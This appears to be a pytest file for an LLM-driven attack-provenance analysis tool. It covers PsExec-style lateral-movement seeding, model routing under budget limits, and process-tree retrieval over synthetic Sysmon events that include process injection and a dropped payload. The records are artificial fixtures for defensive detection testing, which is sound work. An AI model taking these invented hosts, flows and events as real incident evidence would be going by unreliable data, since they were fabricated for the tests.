        store.init_run(run_id="r-s", scenario_id="SC-SINGLE", build_id="b-s", feature_version="v3", config_hash="cfg")
        gid, _ = store.commit_seed_decision(
            run_id="r-s",
            edge_id=201,
            verdict="SUSPICIOUS",
            confidence="HIGH",
            priority=90.0,
            reason="PSEXESVC",
            hypothesis="lateral service",
            questions=[],
            support_edge_ids=[],
            detection_basis={},
            model=FIXED_MODEL_NAME,
            prompt_version="seed-v5",
            create_trace_tasks=True,
        )
        assert gid is not None
        det = DeterministicAuditor(repo, store, run_id="r-s", valid_physical_ids={"pr-s1"}).audit(audit_round=1, persist=False)
        exp = StorylineExporter(repo, store, run_id="r-s", valid_physical_ids={"pr-s1"})
        bundle = exp.build_export_bundle(
            det_report=det,
            audit_attack_steps=[
                {"step_id": "S1", "tactic": "TA0003", "edge_ids": [201], "evidence_ids": ["pr-s1"], "confidence": "HIGH", "description": "新建 PSEXESVC 服务"}
            ],
            allow_degraded_seed_fallback=False,
            persist_selected=False,
        )
        assert bundle.prediction.physical_id_set == ["pr-s1"]
        assert bundle.prediction.ta_physical_ids == {"TA0003": ["pr-s1"]}


def test_v5_tiered_model_routing_and_budget_downgrade() -> None:
    """验证 v5 多模型分层路由：Seed/Trace 走 deepseek-v4.1-flash(none)、Audit/TA 走旗舰 glm-5.3(low)、按单价精确结算且预算吃紧时自动降级 glm-5.3-flash。"""
    from submission_agent.provenance.agents.model_client import (
        MockModelBackend,
        ModelClient,
        RawBackendReply,
        resolve_available_models,
    )

    # 同时验证平台裸名与本地网关厂商前缀名解析
    plat_models = resolve_available_models(
        {"OPENAI_MODEL": '["glm-5.3-flash","glm-5.3","deepseek-v4.1-flash","hy4","hy4-flash"]'}
    )
    assert plat_models["glm-5.3"] == "glm-5.3"
    assert plat_models["deepseek-v4.1-flash"] == "deepseek-v4.1-flash"
    assert plat_models["glm-5.3-flash"] == "glm-5.3-flash"

    local_models = resolve_available_models(
        {"OPENAI_MODEL": '["z-ai/glm-5.3-flash","zai-org/GLM-5.3","deepseek/deepseek-v4.1-flash"]'}
    )
    assert local_models == {
        "glm-5.3-flash": "z-ai/glm-5.3-flash",
        "glm-5.3": "zai-org/GLM-5.3",
        "deepseek-v4.1-flash": "deepseek/deepseek-v4.1-flash",
    }

    cfg = load_config(env={})
    clock = _FakeClock(start=100.0)
    bm = BudgetManager(cfg.budget, cfg.model, clock=clock)
    backend = MockModelBackend(
        lambda msgs, mt, eff: RawBackendReply(
            content='{"ok": true}',
            prompt_tokens=10_000,
            completion_tokens=1_000,
            reasoning_tokens=0 if eff == "none" else 300,
            usage_complete=True,
        )
    )
    client = ModelClient(
        cfg.model,
        bm,
        backend=backend,
        wire_model="z-ai/glm-5.3-flash",
        available_models=local_models,
        clock_fn=clock,
    )

    # 1) Seed -> deepseek-v4.1-flash (none), 计费 10k*2 + 1k*8 = 0.028 元
    r_seed = client.complete_json(
        scenario="S1", messages=[{"role": "user", "content": "seed"}], scenario_cost_cap=1.0, stage="seed"
    )
    assert r_seed.ok and r_seed.model == "deepseek-v4.1-flash"
    assert backend.calls[-1]["model"] == "deepseek/deepseek-v4.1-flash"
    assert backend.calls[-1]["reasoning_effort"] == "none"
    assert r_seed.usage.cost_cny == pytest.approx(0.028, abs=1e-6)

    # 2) Audit -> 旗舰 glm-5.3 (low), 计费 10k*8 + 1k*28 = 0.108 元
    r_audit = client.complete_json(
        scenario="S1", messages=[{"role": "user", "content": "audit"}], scenario_cost_cap=1.0, stage="audit"
    )
    assert r_audit.ok and r_audit.model == "glm-5.3"
    assert backend.calls[-1]["model"] == "zai-org/GLM-5.3"
    assert backend.calls[-1]["reasoning_effort"] == "low"
    assert r_audit.usage.cost_cny == pytest.approx(0.108, abs=1e-6)

    # 3) TA Tagger -> 旗舰 glm-5.3 (low)
    r_ta = client.complete_json(
        scenario="S1", messages=[{"role": "user", "content": "ta"}], scenario_cost_cap=1.0, stage="ta_tagger"
    )
    assert r_ta.ok and r_ta.model == "glm-5.3"
    assert backend.calls[-1]["model"] == "zai-org/GLM-5.3"

    # 4) 预算吃紧时（场景剩 ¥0.05 -> 平滑降级 deepseek-v4.1-flash；极紧剩 ¥0.01 -> 兜底 glm-5.3-flash）
    r_mid = client.complete_json(
        scenario="S2", messages=[{"role": "user", "content": "audit tight"}], scenario_cost_cap=0.05, stage="audit"
    )
    assert r_mid.ok and r_mid.model == "deepseek-v4.1-flash"
    assert backend.calls[-1]["model"] == "deepseek/deepseek-v4.1-flash"
    assert backend.calls[-1]["reasoning_effort"] == "low"

    r_tight = client.complete_json(
        scenario="S3", messages=[{"role": "user", "content": "audit ultra tight"}], scenario_cost_cap=0.01, stage="audit"
    )
    assert r_tight.ok and r_tight.model == "glm-5.3-flash"
    assert backend.calls[-1]["model"] == "z-ai/glm-5.3-flash"
    assert backend.calls[-1]["reasoning_effort"] == "low"


def test_v5_shared_hub_process_isolation_blocks_http_snowball_keeps_injection(tmp_path: Path) -> None:
    """验证共享系统服务宿主 svchost.exe 在纯网络/WFP 放行锚点下不会横向吸纳无关 cmd/PowerShell/其他流，但仍保留进程注入与紧邻落盘写入。"""
    from submission_agent.provenance.storage.repository import ProvenanceRepository
    from submission_agent.provenance.tracing.retrieval import CausalRetriever

    fact_db = tmp_path / "hub_iso.sqlite"
    conn = open_writer_connection(fact_db)
    init_schema(conn, enable_fts5=False)
    conn.executemany(
        "INSERT INTO meta(key, value) VALUES (?, ?);",
        [("scenario_id", "SC-HUB"), ("build_id", "b-hub"), ("fts5_enabled", "false")],
    )
    t0 = 1_704_113_689_000_000
    conn.execute("INSERT INTO entities VALUES (10,'HOST','host:dc-01','dc-01',NULL,NULL,NULL,'{}');")
    conn.execute("INSERT INTO entities VALUES (1,'PROCESS','p:svchost','C:\\Windows\\System32\\svchost.exe',10,?,?,?);", (t0, t0, "{}"))
    conn.execute("INSERT INTO entities VALUES (2,'PROCESS','p:cmd_netstat','C:\\Windows\\System32\\cmd.exe',10,?,?,?);", (t0, t0, "{}"))
    conn.execute("INSERT INTO entities VALUES (3,'PROCESS','p:ps_winrm','C:\\Windows\\System32\\powershell.exe',10,?,?,?);", (t0, t0, "{}"))
    conn.execute("INSERT INTO entities VALUES (4,'PROCESS','p:malware','C:\\Users\\Public\\inj.exe',10,?,?,?);", (t0, t0, "{}"))
    conn.execute("INSERT INTO entities VALUES (5,'FLOW','fl:citrix','10.20.10.10:55316->23.45.127.52:80',10,?,?,?);", (t0, t0, "{}"))
    conn.execute("INSERT INTO entities VALUES (6,'FLOW','fl:other','10.20.10.10:64417->23.45.126.51:80',10,?,?,?);", (t0, t0, "{}"))
    conn.execute("INSERT INTO entities VALUES (7,'FILE','f:drop','C:\\Windows\\Temp\\drop.exe',10,?,?,?);", (t0, t0, "{}"))
    conn.execute("INSERT INTO process_instances VALUES (1,10,1200,?,NULL,NULL,'c:\\windows\\system32\\svchost.exe',NULL,'RESOLVED');", (t0,))
    conn.execute("INSERT INTO process_instances VALUES (2,10,2200,?,NULL,NULL,'c:\\windows\\system32\\cmd.exe',1,'RESOLVED');", (t0 + 5_000_000,))
    conn.execute("INSERT INTO process_instances VALUES (3,10,3300,?,NULL,NULL,'c:\\windows\\system32\\powershell.exe',1,'RESOLVED');", (t0 + 10_000_000,))

    for i in range(1, 7):
        raw_txt = f'{{"event": {i}}}'
        raw_hash = hashlib.sha256(raw_txt.encode("utf-8")).hexdigest()
        conn.execute(
            "INSERT INTO raw_evidence VALUES (?,?,?,'SYSMON','dc-01',?,?,?,'OK',NULL);",
            (f"pr-{i}", f"data/DC-01/s{i}.xml", i, t0 + i * 1_000_000, raw_txt, raw_hash),
        )
    # 101: 锚点 — svchost WFP/CONNECT 放行 Citrix HTTP 下载 (flow=5)
    conn.execute("INSERT INTO edges VALUES (101,'CONNECT_ATTEMPT',1,5,?,?,?,?,1000,10,5,NULL,NULL,'success','RESOLVED','{}');", (t0, t0, t0, t0))
    # 102: 同宿主无关子进程 cmd netstat（应被隔离）
    conn.execute("INSERT INTO edges VALUES (102,'SPAWN',1,2,?,?,?,?,1000,10,NULL,NULL,NULL,'success','RESOLVED','{}');", (t0 + 5_000_000, t0 + 5_000_000, t0 + 5_000_000, t0 + 5_000_000))
    # 103: 同宿主无关子进程 powershell Invoke-Command（应被隔离）
    conn.execute("INSERT INTO edges VALUES (103,'SPAWN',1,3,?,?,?,?,1000,10,NULL,NULL,NULL,'success','RESOLVED','{}');", (t0 + 10_000_000, t0 + 10_000_000, t0 + 10_000_000, t0 + 10_000_000))
    # 104: 同宿主不同流的其他 HTTP 连接 flow=6（应被隔离）
    conn.execute("INSERT INTO edges VALUES (104,'CONNECT_ATTEMPT',1,6,?,?,?,?,1000,10,6,NULL,NULL,'success','RESOLVED','{}');", (t0 - 1_000_000, t0 - 1_000_000, t0 - 1_000_000, t0 - 1_000_000))
    # 105: 紧邻时间窗内的真实载荷落盘（必须保留！）
    conn.execute("INSERT INTO edges VALUES (105,'CREATE_FILE',1,7,?,?,?,?,1000,10,NULL,NULL,NULL,'success','RESOLVED','{}');", (t0 + 2_000_000, t0 + 2_000_000, t0 + 2_000_000, t0 + 2_000_000))
    # 106: 对 svchost 的远程线程注入（必须保留！）
    conn.execute("INSERT INTO edges VALUES (106,'REMOTE_THREAD_CREATE',4,1,?,?,?,?,1000,10,NULL,NULL,NULL,'success','RESOLVED','{}');", (t0 - 3_000_000, t0 - 3_000_000, t0 - 3_000_000, t0 - 3_000_000))
    for i, eid in enumerate((101, 102, 103, 104, 105, 106), 1):
        conn.execute("INSERT INTO edge_evidence VALUES (?,?,'DIRECT','EXACT','{}');", (eid, f"pr-{i}"))
    create_secondary_indexes(conn)
    ok, errs = verify_and_finalize_db(conn)
    assert ok, errs
    conn.close()

    with ProvenanceRepository(fact_db) as repo:
        tools = CausalRetriever(repo)
        anchor = repo.get_edge(101)
        assert anchor is not None
        res = tools.get_process_tree(1, anchor_edge=anchor, direction="both")
        eids = {it.edge_id for it in res.items}
        # 绝不横向拉取无关 cmd/powershell 子进程或无关 HTTP 流
        assert 102 not in eids
        assert 103 not in eids
        assert 104 not in eids
        # 紧邻文件落地与远程线程注入必须完整保留
        assert 105 in eids
        assert 106 in eids
